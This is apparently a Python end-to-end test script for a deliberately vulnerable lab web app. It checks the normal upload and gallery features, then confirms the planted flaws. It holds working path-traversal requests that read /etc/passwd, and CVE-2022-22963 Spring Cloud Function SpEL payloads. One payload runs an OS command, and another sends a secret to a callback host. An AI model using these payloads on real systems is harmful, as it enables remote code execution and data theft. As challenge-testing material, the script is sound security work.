#!/usr/bin/env python3
import base64
import http.server
import http.client
import os
import queue
import re
import threading
import urllib.error
import urllib.parse
import urllib.request

TARGET = os.environ.get("TARGET", "http://inject-target:8080").rstrip("/")
EXPECTED = os.environ["EXPECTED_FLAG"]
CALLBACK_HOST = os.environ.get("CALLBACK_HOST", "inject-player")
CALLBACK_PORT = int(os.environ.get("CALLBACK_PORT", "9000"))
received = queue.Queue()

class CallbackHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        token = urllib.parse.urlsplit(self.path).path.lstrip("/")
        try:
            value = base64.b64decode(token, validate=True).decode("utf-8")
            received.put(value)
        except Exception:
            pass
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, _format, *_args):
        return

def request(path, data=None, headers=None, timeout=12):
    req = urllib.request.Request(TARGET + path, data=data, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            try:
                return response.status, response.read()
            except http.client.IncompleteRead as error:
                # UrlResource on a directory advertises File.length() but streams
                # the shorter native directory listing; preserve the actual bytes.
                return response.status, error.partial
    except urllib.error.HTTPError as error:
        try:
            return error.code, error.read()
        except http.client.IncompleteRead as partial:
            return error.code, partial.partial

def multipart_upload(filename="pixel.png"):
    boundary = "----TTPInjectBoundary"
    png = base64.b64decode(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+/"
        "l6kAAAAASUVORK5CYII="
    )
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
        "Content-Type: image/png\r\n\r\n"
    ).encode() + png + f"\r\n--{boundary}--\r\n".encode()
    status, page = request(
        "/upload",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    assert status == 200, f"upload page returned {status}"
    match = re.search(rb'href="/show_image\?img=([^"]+)"', page)
    if not match:
        match = re.search(rb'src="/show_image\?img=([^"]+)"', page)
    assert match, "successful upload did not return a show_image URL"
    preview = re.search(rb'src="(/gallery/image/[0-9a-f]{32}-[^"]+)"', page)
    assert preview, "upload confirmation did not render the safe image preview"
    return urllib.parse.unquote(match.group(1).decode()), preview.group(1).decode()

def send_expression(expression):
    headers = {
        "Content-Type": "text/plain",
        "spring.cloud.function.routing-expression": expression,
        "User-Agent": "trytopwn-independent-acceptance/1.0",
    }
    # A 500 response is expected for expressions whose side effect succeeds but
    # whose return value is not a registered Function name.
    return request("/functionRouter", data=b"ttp", headers=headers, timeout=12)

def main():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), CallbackHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        print("== Normal application and upload ==")
        status, page = request("/")
        assert status == 200 and b"Zodd Cloud" in page
        status, upload_page = request("/upload")
        assert status == 200 and b"multipart/form-data" in upload_page
        status, blank_gallery = request("/gallery")
        assert status == 200 and b"No images shared yet." in blank_gallery
        uploaded, upload_preview = multipart_upload()
        status, image = request("/show_image?img=" + urllib.parse.quote(uploaded, safe=""))
        assert status == 200 and image.startswith(b"\x89PNG"), "uploaded image did not round-trip"
        status, immediate_preview = request(upload_preview)
        assert status == 200 and immediate_preview == image, "upload confirmation preview did not use the stored image"
        with urllib.request.urlopen(TARGET + upload_preview, timeout=10) as preview_response:
            assert preview_response.headers.get_content_type() == "image/png", "upload preview returned the wrong MIME type"

        # A normal image upload must create a visible gallery item backed by
        # exactly those stored bytes. The vulnerable LFI endpoint is separate.
        status, gallery = request("/gallery")
        assert status == 200 and b"Recently shared images." in gallery
        assert b"pixel.png" in gallery and b"/gallery/image/" in gallery
        safe_photo = re.search(rb'href="(/gallery/image/[0-9a-f]{32}-pixel\.png)"', gallery)
        assert safe_photo, "Uploaded image is not listed by the real gallery"
        status, safe_image = request(safe_photo.group(1).decode())
        assert status == 200 and safe_image == image, "Gallery image bytes differ from stored upload"
        status, filtered = request("/gallery?q=pixel")
        assert status == 200 and b"pixel.png" in filtered and b"/gallery/image/" in filtered
        status, missing = request("/gallery?q=does-not-match")
        assert status == 200 and b"No matching images." in missing and b"/gallery/image/" not in missing
        print("PASS: real uploaded image gallery, safe PNG preview and working search")
        # Multipart filenames are untrusted. They must not escape the upload
        # directory even though the separate show_image route intentionally
        # retains its UrlResource path traversal behavior.
        malicious_name = "../../../../../../../tmp/ttp-inject-upload-traversal.png"
        stored_malicious, _ = multipart_upload(malicious_name)
        assert "/" not in stored_malicious and "\\" not in stored_malicious and ".." not in stored_malicious
        status, outside_file = request("/show_image?img=" + urllib.parse.quote("../../../../../../tmp/ttp-inject-upload-traversal.png", safe=""))
        assert not (status == 200 and outside_file.startswith(b"\x89PNG")), "multipart filename wrote an image outside the upload directory"
        print("PASS: multipart filename traversal is blocked without changing the intentional show_image LFI")
        print("PASS: Zodd Cloud pages, upload confirmation preview and correct image MIME")
        for route in ("/", "/upload", "/gallery", "/blogs", "/register", "/release_notes"):
            page_status, page_body = request(route)
            assert page_status == 200 and b'href="/release_notes"' in page_body, f"release notes navigation missing on {route}"
        blog_status, blog_page = request("/blogs")
        assert blog_status == 200 and b"Full article coming soon" in blog_page and b'href="#"' not in blog_page
        print("PASS: release notes reachable from all public pages; unavailable blog articles are not dead links")

        print("== Directory listing and file disclosure ==")
        status, listing = request("/show_image?img=..")
        assert status == 200 and b"uploads" in listing and b"resources" in listing
        status, passwd = request("/show_image?img=" + urllib.parse.quote("../../../../../../etc/passwd", safe=""))
        assert status == 200 and b"root:x:0:0:" in passwd and b"frank:x:1000:" in passwd
        status, pom = request("/show_image?img=../../../pom.xml")
        assert status == 200 and b"<version>2.6.5</version>" in pom
        assert b"<java.version>11</java.version>" in pom
        assert b"<version>3.2.2</version>" in pom
        print("PASS: Java UrlResource directory listing and traversal disclose /etc/passwd and exact pom.xml")

        print("== Verify the Flag seed is not LFI-readable ==")
        status, hidden_seed = request("/show_image?img=" + urllib.parse.quote("../../../../../../opt/inject/flags/web.txt", safe=""))
        assert status != 200 or EXPECTED.encode() not in hidden_seed
        print("PASS: the startup-loaded Flag seed is absent from the LFI-readable filesystem")

        print("== Harmless OS command execution through the real CVE endpoint ==")
        marker = "T(java.lang.Runtime).getRuntime().exec('touch /tmp/ttp-inject-rce-proof')"
        send_expression(marker)
        status, marker_body = request("/show_image?img=" + urllib.parse.quote("../../../../../../tmp/ttp-inject-rce-proof", safe=""))
        assert status == 200, "Spring Cloud Function expression did not create the marker file"
        print("PASS: CVE routing-expression executed a real OS command as the application user")

        print("== Retrieve the exact versioned Web Flag through SpEL ==")
        expression = (
            "new java.net.URL('http://" + CALLBACK_HOST + ":" + str(CALLBACK_PORT) + "/' + "
            "T(java.util.Base64).getEncoder().encodeToString("
            "T(com.example.WebApp.security.FlagVault).reveal().getBytes())).openStream()"
        )
        send_expression(expression)
        try:
            actual = received.get(timeout=15)
        except queue.Empty as error:
            raise AssertionError("no callback received from the vulnerable routing expression") from error
        assert actual == EXPECTED, "SpEL callback Flag did not match the CI Manifest and Challenge answer"
        print("PASS: real CVE-2022-22963 SpEL evaluation returned the exact versioned Challenge Flag")
        print("Inject single-target Web E2E: PASS")
    finally:
        server.shutdown()
        server.server_close()

if __name__ == "__main__":
    main()
